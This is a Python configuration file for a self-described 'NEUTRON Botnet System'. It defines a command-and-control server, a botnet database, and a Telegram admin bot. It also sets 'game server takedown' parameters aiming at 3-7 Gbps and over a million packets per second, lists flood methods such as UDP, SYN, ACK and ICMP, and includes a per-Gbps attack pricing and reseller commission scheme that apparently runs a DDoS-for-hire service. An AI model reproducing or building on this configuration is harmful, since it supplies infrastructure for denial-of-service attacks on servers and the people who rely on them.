# config.py
"""
Central configuration for NEUTRON Botnet System
Author: NEUTRONNNN_KILLER
"""

import os
from typing import Dict, List, Optional
from dotenv import load_dotenv

load_dotenv()

class Config:
    # ========== CENTRAL C2 CONFIGURATION ==========
    C2_HOST: str = os.getenv("C2_HOST", "0.0.0.0")
    C2_PORT: int = int(os.getenv("C2_PORT", "5555"))
    C2_SECRET_KEY: str = "c2_secret_8f4e2d1c9a7b6e5f4d3c2b1a9e8d7c6f5e4d3c2b1a"

    # ========== DATABASE CONFIGURATION ==========
    DATABASE_URL: str = os.getenv("DATABASE_URL", "postgresql://neutron:neutron123@localhost:5432/botnet_db")
    REDIS_URL: str = os.getenv("REDIS_URL", "redis://localhost:6379/0")
    
    # ========== API SERVER CONFIGURATION ==========
    API_HOST: str = os.getenv("API_HOST", "0.0.0.0")
    API_PORT: int = int(os.getenv("API_PORT", "8000"))
    API_SECRET_KEY: str = "api_secret_9f8e7d6c5b4a3e2d1c0b9a8f7e6d5c4b"
    JWT_SECRET: str = "neutron_jwt_9f8e7d6c5b4a3e2d1c0b9a8f7e6d5c4b3a2e1d0c9b8a7f6e5d4c3b2a1"
    JWT_ALGORITHM: str = "HS256"
    JWT_EXPIRY_HOURS: int = 24
    
    # ========== TELEGRAM BOT CONFIGURATION ==========
    TELEGRAM_BOT_TOKEN: str = os.getenv("TELEGRAM_BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
    TELEGRAM_ADMIN_IDS: List[int] = [int(x) for x in os.getenv("TELEGRAM_ADMIN_IDS", "123456789").split(",")]
    
    # ========== GAME SERVER TAKEDOWN SETTINGS (3-7 Gbps, 1M+ PPS) ==========
    GAME_SERVER = {
        "MIN_BANDWIDTH_GBPS": 3.0,
        "MAX_BANDWIDTH_GBPS": 7.0,
        "OPTIMAL_BANDWIDTH_GBPS": 5.0,
        "MIN_PPS": 1_000_000,
        "OPTIMAL_PPS": 1_500_000,
        "MIN_DURATION_SEC": 30,
        "OPTIMAL_DURATION_SEC": 45,
        "MAX_DURATION_SEC": 300
    }
    
    # ========== ATTACK CONFIGURATION ==========
    MAX_ATTACK_DURATION_SECONDS: int = 3600
    DEFAULT_ATTACK_METHOD: str = "UDP"
    DEFAULT_THREADS: int = 12
    DEFAULT_METHOD_CODE: int = 0
    BINARY_PATH: str = "./neutron_killer"
    
    ATTACK_METHODS: List[str] = ["UDP", "TCP", "SYN", "ACK", "SYN_ACK", "ICMP", "UDP_FRAGMENT"]
    
    # ========== BANDWIDTH CONFIGURATION ==========
    AUTO_DETECT_BANDWIDTH: bool = True
    MIN_BANDWIDTH_GBPS: float = 3.0
    MAX_BANDWIDTH_GBPS: float = 7.0
    
    # ========== SOURCE CONFIGURATION ==========
    SOURCE_HEARTBEAT_INTERVAL: int = 10
    SOURCE_OFFLINE_TIMEOUT: int = 30
    
    # ========== BOT CONFIGURATION ==========
    BOT_HEARTBEAT_INTERVAL: int = 30
    BOT_OFFLINE_TIMEOUT: int = 90
    
    # ========== RATE LIMITING ==========
    RATE_LIMIT_CALLS: int = 500
    RATE_LIMIT_PERIOD: int = 60
    
    # ========== LOGGING ==========
    LOG_LEVEL: str = os.getenv("LOG_LEVEL", "INFO")
    LOG_FILE: str = "botnet.log"
    
    # ========== DEFAULT SOURCES ==========
    DEFAULT_SOURCES: List[Dict] = []
    
    # ========== COIN/BALANCE SYSTEM ==========
    DEFAULT_USER_BALANCE: int = 1000
    ATTACK_COST_PER_GBPS: int = 10
    RESELLER_COMMISSION_RATE: float = 0.20
    
    # ========== BACKUP CONFIGURATION ==========
    BACKUP_PATH: str = "/var/backups/botnet"
    AUTO_BACKUP_HOURS: int = 24
    
    # ========== PROMETHEUS METRICS ==========
    ENABLE_METRICS: bool = True
    METRICS_PORT: int = 9090

config = Config()